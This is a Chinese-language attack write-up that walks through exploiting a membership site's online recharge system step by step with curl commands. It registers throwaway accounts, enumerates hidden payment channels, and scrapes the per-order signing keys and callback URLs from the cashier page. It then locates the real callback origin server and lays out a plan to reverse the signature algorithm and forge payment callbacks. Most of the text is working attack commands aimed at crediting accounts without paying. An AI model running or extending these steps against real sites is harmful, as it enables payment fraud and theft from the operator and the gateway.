## 漏洞：隐藏第三方在线支付通道可枚举下单 + 收银台明文泄露网关回调地址与每单签名要素 + 回调真实源站定位

### 前置条件
- 目标为自研 /api 会员站（Laravel/Sanctum 风格，Bearer JWT），有在线充值面。
- 注册接口无验证码（本例 /api/member/register 直接签发 JWT）。
- 出网可达站点与第三方支付网关域（本例 Cloudflare 前置；本机直连用 `--noproxy '*'`；除 curl 外，python requests 会因 CF TLS 指纹被断，优先 curl）。

### 请求/命令（按顺序）
```bash
BASE=https://<站点域名>
# 1) 匿名注册拿 JWT
JWT=$(curl -s --noproxy '*' -X POST "$BASE/api/member/register" \
 -H 'Content-Type: application/json' \
 -d '{"name":"t'$RANDOM'","phone":"0'$RANDOM'0001","password":"Passw0rd!a1","password_confirmation":"Passw0rd!a1","qk_pwd":"123456","register_site":"'$BASE'","is_mobile":1,"lang":"th","currency":"THB","dial_code":"66"}' \
 | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 2) 公示通道列表（此处通常为空，看不到隐藏通道）
curl -s --noproxy '*' "$BASE/api/payment/online/list" -H "Authorization: Bearer $JWT"

# 3) 枚举 payment_id 下单（1..40 全扫，找未被列表公示却放行的通道）
for id in $(seq 1 40); do
 r=$(curl -s --noproxy '*' -X POST "$BASE/api/recharge/online" \
 -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
 -d "{\"money\":500,\"payment_type\":\"online_usdt\",\"payment_id\":$id}")
 echo "$id => $r"
done
```
判据：绝大多数 id 返回 400「该支付通道已关闭」/「该支付方式不是第三方支付」；个别 id（本例 28）返回
`200 {"status":"success","message":"提交成功，请支付","pay_url":"https://<支付网关>/MerchantTransfer?SessionID=...&SID=...&Merchant=..."}` = 隐藏通道成立。

```bash
# 4) 打开收银台页面，抓 hidden input 里的网关配置/每单签名要素
curl -s --noproxy '*' "$PAY_URL" -o cashier.html
grep -oE 'name="(Merchant|Customer|Reference|Amount|Datetime|BackURI|Key|ClientIP)"[^>]*value="[^"]*"' cashier.html
```
典型明文：`Merchant=<商户号> Customer=<会员名> Reference=<每单流水号,如20261110202137rHBnj> Amount=<金额> Datetime=<下单时间> BackURI=https://<站点>/pay/callback/<id> Key=<32位hex,每单一张> ClientIP=<出口IP>`。
→ 这套 hidden 字段即「下单契约 + 回调验签要素」全集（Merchant/Reference/Amount/Datetime/BackURI/Key），每单独立，任意匿名会员下单即可获得。

```bash
# 5)【关键差分】回调真实落点定位
# 站点域名上的同路径多为 nginx 静态前缀（GET-only），POST 被 405
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -X POST "https://<站点域名>/pay/callback/<id>" -d 'test=1' # 常见 405
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' "https://<站点域名>/pay/callback/<id>" # GET 回落 SPA index.html
# 真正的免审入账回调后端常在网关另起的源站域名（本例 target183.example.com）：
curl -s -i --noproxy '*' -X POST "https://<回调源站域名>/pay/callback/<id>" -d 'test=1' # 本例 HTTP 200 正文 "error sign"
```

### 判据 / 结论
- 通道列表为空 ≠ 无在线通道；下单接口只校验 payment_id 白名单/状态，不看是否公示 → 隐藏通道暴露面。
- 收银台明文下发 BackURI 与每单签名 Key + Reference/Amount/Datetime：构成完整回调验签要素，无需自己逆向即可拿到「待签参数集」。
- **回调真实落点差分**：`POST <站点域名>/pay/callback/<id>` → 405 Not Allowed（nginx），`GET` 回 SPA index.html（与首页同 md5），说明站点上该前缀是 nginx 静态托管、非 Laravel 路由；而 `POST <回调源站域名>/pay/callback/<id>` → 200 正文 `error sign`，说明后端回调路由真实存在并在做签名校验。免审入账链路就落在后者，目前仅差验签算法。

### 失败常见原因
- 注册 422：缺 password_confirmation / qk_pwd 等字段，或 phone 格式/长度不符（含 dial_code 需与号码匹配）。
- 全部 payment_id 都 400：该站在线通道确实全关，或下单需真实余额/风控（扩大扫到 1..100）。
- pay_url 拿不到：money 低于通道限额，或 payment_type 与通道真实类型不匹配（本例需 online_usdt）。
- 收银台 403/超时：网关按出口 IP 或 Referer 限制，换干净出口 / 带浏览器 UA。
- 回调伪造只看到 405：别停在站点域名上，先确认是否有独立回调源站域名（对同一 `/pay/callback/<id>` 试 POST，看是否回 `error sign` 之类的验签拒答），再决定是否继续逆向验签。

### 后续利用方向
- 扩大 payment_id 范围找更多隐藏通道（不同网关/币种）。
- 手上有 Key/BackURI/Merchant/Reference/Amount/Datetime 全套待签参数 + 真实回调源站，下一步是逆向网关验签算法（试 MD5/排序/拼接等常见方案，用「改了参数是否仍回 error sign / 变成其它错误」做差分判定）。
- 资金出口真正在后台自动匹配链上流水，需与回调验签或提现 account 可控（见同站 /api/drawing 条目）合链考虑。